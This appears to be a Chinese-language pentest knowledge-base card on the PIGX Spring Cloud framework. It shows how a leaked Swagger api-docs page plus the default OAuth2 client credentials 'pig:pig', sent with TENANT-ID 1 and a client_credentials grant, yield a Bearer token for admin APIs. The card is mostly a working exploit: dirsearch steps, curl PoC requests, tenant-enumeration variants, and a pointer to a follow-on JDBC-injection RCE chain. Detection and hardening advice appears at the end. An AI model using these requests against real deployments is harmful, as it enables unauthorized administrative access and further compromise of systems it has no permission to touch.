---
id: web-java-framework-pigx-default-oauth2-client-credentials-swagger-token
title: PIGX 微服务框架默认 OAuth2 客户端凭据 pig:pig：Swagger api-docs 泄露后台接口后，Basic Base64(pig:pig) + TENANT-ID 1 + client_credentials 换 access_token
type: scenario
domain: web
path: web/java/framework
technique: pigx-default-oauth2-client-credentials-swagger-token
tags:
- web
- java
- pigx
- spring-cloud
- oauth2
- default-credentials
- client-credentials
- swagger
- api-docs
- auth-bypass
- token
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1548
  verified_at: '2026-12-25T19:33:57+08:00'
  notes: 已对照原文与截图核对；api-docs 泄露、pig:pig Basic、TENANT-ID 1、client_credentials/scope=server、access_token 响应(expires_in 43199)与 424 响应一致；目标域名与凭据已脱敏。
url: /docs/web/java/framework/web-java-framework-pigx-default-oauth2-client-credentials-swagger-token/
draft: false
kb_aliases:
- PIGX 默认凭据
- pig:pig
- PIGX OAuth2 客户端凭据
- api/admin/oauth2/token
- Swagger api-docs 泄露后台接口
- TENANT-ID 1 client_credentials
- PIGX 默认客户端换 token
- PIGX 微服务后台认证绕过
---

## 一句话结论

企业官网遗留的 `/api/admin/v3/api-docs`（OpenAPI 3.0 文档，文中约 529KB）与 `/api/admin/doc.html` 暴露了 PIGX 微服务后台接口与认证方式；PIGX 框架 OAuth2 客户端默认凭据为 `pig:pig`，只需向 `/api/admin/oauth2/token` 发送 `Authorization: Basic Base64("pig:pig")`、`TENANT-ID: 1` 与 `grant_type=client_credentials&scope=server` 即可换到 Bearer `access_token`（返回 `scope: server`、`expires_in: 43199`），随后可用它访问 `/api/admin/dsconf` 等需要 Bearer Token 的管理接口（无 token 时返回 HTTP 424 / 用户凭证已过期）。

## 原理

- **Swagger/OpenAPI 文档泄露**：生产环境未关闭或未鉴权的 `/api/admin/v3/api-docs` 返回完整 OpenAPI 3.0 规范（含全部路径、请求参数与认证说明），`/api/admin/doc.html` 为文档 UI。`securitySchemes` 里能看到 `Authorization`（如 `{/gateway:9999/admin/oauth2/token}`）与 OAuth2 token 端点，攻击者据此得知后台接口清单（`/api/admin/oauth2/token`、`/api/admin/dsconf`、`/api/admin/dsconf/list`、`/api/admin/dsconf/page`、`/api/admin/sys/user/info` 等）与鉴权方式。
- **PIGX 默认 OAuth2 客户端凭据**：PIGX（pig4cloud）微服务框架默认把 OAuth2 客户端 `client_id`/`client_secret` 都设为 `pig`（即 `pig:pig`）；Spring OAuth2 的 `client_credentials` 模式用 `Authorization: Basic Base64(client_id:client_secret)` 认证客户端。
- **多租户头**：PIGX 以 `TENANT-ID: 1` 指定租户（默认租户编号常见为 1）；`scope=server` 表示服务端/后台范围。
- **为什么是认证绕过**：`/api/admin/oauth2/token` 是面向客户端的 token 端点，不校验来源域/浏览器上下文；拿到默认 client 凭据的任何人都能换 token。文档泄露把"需要什么接口、怎么认证"直接告诉攻击者，默认凭据则给出钥匙，两者组合即从匿名到后台 API 的访问。
- **认证失败的提示**：无 token 访问 `/api/admin/dsconf` 返回 `HTTP 424` 与 `{"code":1,"msg":"用户凭证已过期","data":null,"ok":false}`（截图 data 为 `Full authentication is required to access this resource`），表明接口存在但受 Bearer 保护。

## 触发条件

- 目标为 PIGX（pig4cloud）微服务框架部署的后台系统，OAuth2 客户端仍使用默认 `pig:pig` 凭据（未改 client_secret）。
- `/api/admin/oauth2/token` 从攻击者所在网络可达；已知 `TENANT-ID`（默认常见为 1）与 `scope`（文中为 `server`）。
- 存在泄露的 Swagger/OpenAPI 文档（本文 `/api/admin/v3/api-docs`、`/api/admin/doc.html`）或从 JS/前端配置获知后台接口路径与 token 端点。
- 网关未对 token 端点做来源 IP 限制/强验证码等额外控制。

## 利用步骤

1. **目录扫描找文档**：`dirsearch -u https://target -e php,html,js,json -t 50`，发现 `200` 的 `/api/admin/v3/api-docs`（约 529KB）与 `/api/admin/doc.html`（约 12KB）；`/api/admin/actuator/env` 之类为 404。
2. **解析 API 文档**：访问 `/api/admin/v3/api-docs`，得到 `/api/admin/oauth2/token`（POST，Basic Auth）、`/api/admin/dsconf`（POST，Bearer）、`/api/admin/dsconf/list`、`/api/admin/dsconf/page`、`/api/admin/sys/user/info` 等接口；从文档的认证说明识别出系统使用 PIGX 框架及其 OAuth2 端点。
3. **确认接口受保护**：无 token `POST /api/admin/dsconf` 返回 HTTP 424 `{"code":1,"msg":"用户凭证已过期",...}`。
4. **默认凭据换 token**：`POST https://target/api/admin/oauth2/token`，`Authorization: Basic $(echo -n 'pig:pig' | base64)`，`TENANT-ID: 1`，body `grant_type=client_credentials&scope=server`。
5. **使用 token**：响应 `{"access_token":"...","scope":"server","token_type":"Bearer","expires_in":43199}`；之后请求头带 `Authorization: Bearer $TOKEN`、`TENANT-ID: 1` 访问 `/api/admin/dsconf` 等接口，例如进入数据源配置的 JDBC 参数注入（见关联卡）。

## PoC

```bash
# 4) PIGX 默认 OAuth2 客户端凭据换 token
curl -s -X POST 'https://target/api/admin/oauth2/token' \
  -H "Authorization: Basic $(echo -n 'pig:pig' | base64)" \
  -H 'TENANT-ID: 1' \
  --data 'grant_type=client_credentials&scope=server'
# -> {"access_token":"<uuid>","scope":"server","token_type":"Bearer","expires_in":43199}

# 2/3) 文档与受保护接口探测
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' 'https://target/api/admin/v3/api-docs'   # 200 ~529KB
curl -s -X POST 'https://target/api/admin/dsconf' -H 'Content-Type: application/json' --data '{"name":"test"}'
# -> HTTP 424 {"code":1,"msg":"用户凭证已过期","data":null,"ok":false}

# 5) 带 token 访问
curl -s 'https://target/api/admin/dsconf/list' -H "Authorization: Bearer $TOKEN" -H 'TENANT-ID: 1'
```

注：截图中的 `Authorization: Basic cGlnOnBpZw==` 解码即 `pig:pig`；文中目标域名已脱敏为 `target`。

## 变体与关联

- **关联（后续链路）**：[[web-java-component-pigx-dsconf-dsname-jdbc-url-injection-socketfactory-rce]]（拿到 Bearer 后经 `/api/admin/dsconf` 的 `dsName` 拼接注入 JDBC 参数，`socketFactory` 加载远程 Spring XML 实现 RCE）。
- **关联（同类默认/前端泄露凭据）**：[[web-generic-auth-oauth-basic-clientid-appid-userid-login-takeover]]（前端 chunk 泄露 OAuth clientId/appId 以 Basic 换 token）、[[web-generic-auth-oauth-commented-js-client-secret-register-ownerid-admin]]（注释里的 client_secret）、[[web-java-framework-bladex-log-api-list-credential-leak]]（同类 Java 框架接口/凭据泄露）。
- **变体**：PIGX 其它默认配置/口令（升级版本、不同模块的默认凭据）；`TENANT-ID` 可枚举 1..N 与不同租户；OAuth2 `password` 模式/其它 grant_type 也可尝试；Swagger 入口还可能是 `/v2/api-docs`、`/swagger-ui.html`、`/doc.html`、gateway 前缀 `/gateway:9999/admin/...`。
- **变体**：若 `pig:pig` 已改，查文档/前端 JS/配置文件是否泄露其它 client_id、client_secret 或硬编码 token。
- **边界**：仅当目标未修改默认 OAuth2 客户端凭据且 token 端点可达时成立；client_credentials 获得的权限受网关与 scope 配置限制（文中 scope=server 足以访问后台接口）；若网关限制 token 端点来源、开启 IP 白名单/强验证码即失效。

## 检测与防御

- **立即修改默认凭据**：PIGX 部署时修改默认 OAuth2 客户端 `pig:pig`（强随机 client_secret），禁用不用的客户端与 grant_type。
- **收口文档**：生产环境关闭或鉴权 `/v3/api-docs`、`/v2/api-docs`、`/doc.html`、`/swagger-ui*`；网关层限制后台路径仅内网/运维网可达。
- **网关与令牌**：`/api/admin/oauth2/token` 限制来源 IP/频率、记录审计；校验 `TENANT-ID` 与 client 绑定；短 `expires_in` 并监控 token 滥用。
- **检测信号**：对 `/api/admin/v3/api-docs`、`/api/admin/doc.html` 的 200 访问；`/api/admin/oauth2/token` 请求头 `Authorization: Basic cGlnOnBpZw==`（`pig:pig`）与 `TENANT-ID: 1`、`grant_type=client_credentials`；同一 IP 换 token 后立即调用 `/api/admin/dsconf*` 等管理接口；多次不同 `TENANT-ID` 探试。
